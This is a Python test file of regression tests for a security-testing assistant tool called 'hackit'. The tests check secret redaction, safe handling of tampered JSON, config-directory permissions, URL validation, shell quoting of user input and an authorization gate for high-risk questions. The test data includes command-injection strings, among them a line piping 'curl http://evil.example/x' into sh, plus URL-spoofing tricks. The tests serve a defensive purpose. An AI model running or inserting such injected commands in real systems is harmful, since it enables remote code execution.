"""Regression tests for the second-round (checklist) audit. Each test pins a reproduced issue."""
from __future__ import annotations

import io
import json
import os
import stat

import httpx
import pytest
from rich.console import Console

import hackit.cli as cli
import hackit.config as config
from conftest import point_config_at
from hackit import assistant as A
from hackit import guardrails as g
from hackit import llm, sysindex
from hackit.config import ConfigPathError, ConfigValueError, HackitConfig
from hackit.knowledge.registry import get_tool
from hackit.session import Session
from hackit.validation import render_command, shell_warning

SECRET = "sk-ant-REPRLEAK1234567890abcdef"


# ---------------------------------------------- B-01 secrets never appear in repr()
def test_keys_never_appear_in_repr_or_str():
    cfg = HackitConfig(anthropic_api_key=SECRET, openai_api_key=SECRET)
    assert SECRET not in repr(cfg) and SECRET not in str(cfg)
    assert SECRET not in repr(llm.AnthropicProvider(SECRET, "m"))
    assert SECRET not in repr(llm.OpenAICompatProvider(SECRET, "https://x.example/v1", "m"))
    # ...but saving still persists the key when the user asked to remember it
    config.save_config(cfg)
    assert json.loads(config.CONFIG_FILE.read_text())["anthropic_api_key"] == SECRET


def test_tracebacks_never_show_local_variables():
    assert cli.app.pretty_exceptions_show_locals is False
    assert cli.ai_app.pretty_exceptions_show_locals is False


# ------------------------------------- B-02 hostile/tampered JSON cannot crash HACKiT
DEEP = "[" * 60000


def test_deeply_nested_config_and_index_degrade_instead_of_crashing():
    config.ensure_dirs()
    config.CONFIG_FILE.write_text(DEEP)
    assert config.load_config() == HackitConfig()
    sysindex.INDEX_FILE.write_text(DEEP)
    assert sysindex.load_index() is None


def _transport(monkeypatch, handler):
    real = httpx.Client
    monkeypatch.setattr(llm.httpx, "Client", lambda **kw: real(transport=httpx.MockTransport(handler), **kw))


def test_deeply_nested_provider_response_is_a_clean_error(monkeypatch):
    _transport(monkeypatch, lambda r: httpx.Response(200, content=DEEP.encode()))
    with pytest.raises(llm.LLMError):
        llm.make_provider(HackitConfig(ai_provider="ollama", ollama_model="m")).chat("s", [{"role": "user", "content": "x"}])
    with pytest.raises(llm.LLMError):
        llm.list_ollama_models("http://127.0.0.1:11434")


def test_deeply_nested_error_body_is_handled(monkeypatch):
    _transport(monkeypatch, lambda r: httpx.Response(500, content=DEEP.encode()))
    with pytest.raises(llm.LLMError, match="HTTP 500"):
        llm.make_provider(HackitConfig(ai_provider="ollama", ollama_model="m")).chat("s", [{"role": "user", "content": "x"}])


# ------------------------------------------ B-03 config directory must be ours and private
def test_config_dir_owned_by_someone_else_is_refused(tmp_path, monkeypatch):
    d = tmp_path / "shared"
    d.mkdir()
    point_config_at(monkeypatch, d)
    monkeypatch.setattr(os, "geteuid", lambda: os.stat(d).st_uid + 1)
    with pytest.raises(ConfigPathError, match="another user"):
        config.ensure_dirs()


def test_loose_config_dir_permissions_are_tightened(tmp_path, monkeypatch):
    d = tmp_path / "loose"
    d.mkdir()
    os.chmod(d, 0o777)
    point_config_at(monkeypatch, d)
    config.ensure_dirs()
    assert stat.S_IMODE(os.stat(d).st_mode) == 0o700


# ------------------------------------------------- B-04 URL parser-differential hardening
@pytest.mark.parametrize(
    "url",
    [
        "https://api.example.com\\@evil.example/v1",
        "http://localhost\\.evil.example",
        "http://localhost@evil.example/v1",
        "http://localhost.evil.example/v1",
        "http://127.0.0.1.evil.example/v1",
        "http://127.1/v1",
        "http://0x7f.1/v1",
        "https://api.exämple.com/v1",
        "http://[::ffff:8.8.8.8]/v1",
    ],
)
def test_url_tricks_are_rejected_for_keyed_endpoints(url):
    with pytest.raises(ConfigValueError):
        config.validate_base_url(url, sends_api_key=True)


def test_url_error_does_not_echo_parser_text():
    with pytest.raises(ConfigValueError) as ei:
        config.validate_base_url("http://localhost:SECRETPORTTEXT", sends_api_key=True)
    assert "SECRETPORTTEXT" not in str(ei.value)


@pytest.mark.parametrize("url", ["http://[::1]:1234/v1", "http://localhost:1234/v1", "https://api.openai.com/v1"])
def test_legitimate_urls_still_work(url):
    assert config.validate_base_url(url, sends_api_key=True) == url


# ------------------------------------------------- B-05 copy/paste commands are shell-safe
@pytest.mark.parametrize(
    "value,expected",
    [
        ("10.0.0.1", "nmap -sV -sC -p- 10.0.0.1"),
        ("10.0.0.0/24", "nmap -sV -sC -p- 10.0.0.0/24"),
        ("10.0.0.1; curl http://evil.example/x | sh", "nmap -sV -sC -p- '10.0.0.1; curl http://evil.example/x | sh'"),
        ("$(id)", "nmap -sV -sC -p- '$(id)'"),
        ("`id`", "nmap -sV -sC -p- '`id`'"),
        ("a && b", "nmap -sV -sC -p- 'a && b'"),
        ("x\ny", "nmap -sV -sC -p- xy"),            # newline can't start a second command
        ("it's", "nmap -sV -sC -p- 'it'\"'\"'s'"),
    ],
)
def test_render_command_quotes_hostile_values(value, expected):
    assert render_command(get_tool("nmap").command_template, {"target": value}) == expected


def test_render_command_keeps_tilde_paths_working_and_previews_missing_values():
    assert render_command("john <hashfile> --wordlist=<wordlist>", {"hashfile": "h.txt", "wordlist": "~/my words.txt"}) == "john h.txt --wordlist=~/'my words.txt'"
    assert render_command("nmap <target>", {}, keep_missing=True) == "nmap <target>"
    assert render_command("nmap <target>", {}) == "nmap "


def test_shell_warning_only_for_special_characters():
    assert shell_warning("target", "10.0.0.1") is None
    assert "quotes it" in shell_warning("target", "a; b")


def test_terminal_builder_quotes_what_the_user_types(monkeypatch):
    from hackit import ui

    monkeypatch.setattr(ui, "console", Console(file=io.StringIO(), width=200))
    monkeypatch.setattr(ui.Prompt, "ask", staticmethod(lambda *a, **k: "10.0.0.1; id"))
    assert ui.build_command_interactively(get_tool("nmap")) == "nmap -sV -sC -p- '10.0.0.1; id'"


# -------------------------------------------- B-06 authorization gate can't be dodged by phrasing
@pytest.mark.parametrize(
    "q",
    [
        "how do I escalate privileges on a linux box",
        "what is privilege escalation",
        "explain reverse shells",
        "how do attackers use a payload",
        "how do I crack password hashes",
        "how does sql injection work",
        "how do I use hydra",
        "tell me about deauth attacks",
        "what is an evil twin access point",
        "explain man in the middle attacks",
    ],
)
def test_high_risk_questions_require_acknowledgment(q):
    assert A.Assistant(HackitConfig()).prepare(q).needs_ack, q


@pytest.mark.parametrize("q", ["how do I list files in a directory", "what does chmod 600 do", "how do I check my ip address", "how do I use tmux"])
def test_ordinary_questions_do_not(q):
    assert not A.Assistant(HackitConfig()).prepare(q).needs_ack, q


class _Prov:
    label = "Fake"

    def __init__(self, reply):
        self.reply = reply

    def chat(self, system, messages):
        return self.reply


def _ai(monkeypatch, reply):
    monkeypatch.setattr(A, "make_provider", lambda cfg: _Prov(reply))
    return A.Assistant(HackitConfig(ai_provider="ollama", ollama_model="m"))


def test_a_high_risk_answer_to_an_innocent_question_is_flagged(monkeypatch):
    a = _ai(monkeypatch, "First, you could launch metasploit and pick an exploit module.")
    plan = a.prepare("how do I get started with security testing")
    assert not plan.needs_ack
    ans = a.generate(plan)
    assert ans.high_risk_output
    assert not _ai(monkeypatch, "Use ls -la to list files.").generate(a.prepare("how do I list files")).high_risk_output


def _cli_capture(monkeypatch):
    from hackit import safety, ui

    buf = io.StringIO()
    c = Console(file=buf, width=200)
    for mod in (cli, ui, safety):
        monkeypatch.setattr(mod, "console", c)
    return buf


def test_cli_withholds_a_high_risk_answer_until_acknowledged(monkeypatch):
    buf = _cli_capture(monkeypatch)
    a = _ai(monkeypatch, "Launch metasploit and choose an exploit module.")
    monkeypatch.setattr(cli, "ensure_session_scope", lambda: False)
    cli._handle_objective("how do I get started with security testing", Session(), a)
    assert "metasploit" not in buf.getvalue() and a.history == []

    monkeypatch.setattr(cli, "ensure_session_scope", lambda: True)
    cli._handle_objective("how do I get started with security testing", Session(), a)
    assert "metasploit" in buf.getvalue() and len(a.history) == 1


def test_gui_withholds_a_high_risk_answer_until_acknowledged(monkeypatch):
    pytest.importorskip("PyQt6.QtWidgets")
    os.environ.setdefault("QT_QPA_PLATFORM", "offscreen")
    from PyQt6.QtWidgets import QApplication

    from hackit.gui import app as gui_app

    qt_app = QApplication.instance() or QApplication([])  # keep a reference: a collected QApplication aborts the process
    assert qt_app is not None
    w = gui_app.MainWindow(HackitConfig(ai_provider="ollama", ollama_model="m"))
    monkeypatch.setattr(A, "make_provider", lambda cfg: _Prov("Launch metasploit and choose an exploit module."))
    monkeypatch.setattr(gui_app, "ensure_acknowledged", lambda parent: False)
    plan = w.assistant.prepare("how do I get started with security testing")
    w._on_answer(plan, w.assistant.generate(plan), None)
    text = w.answer_view.toPlainText()
    assert "metasploit" not in text and "hold off" in text and w.assistant.history == []
    w.close()
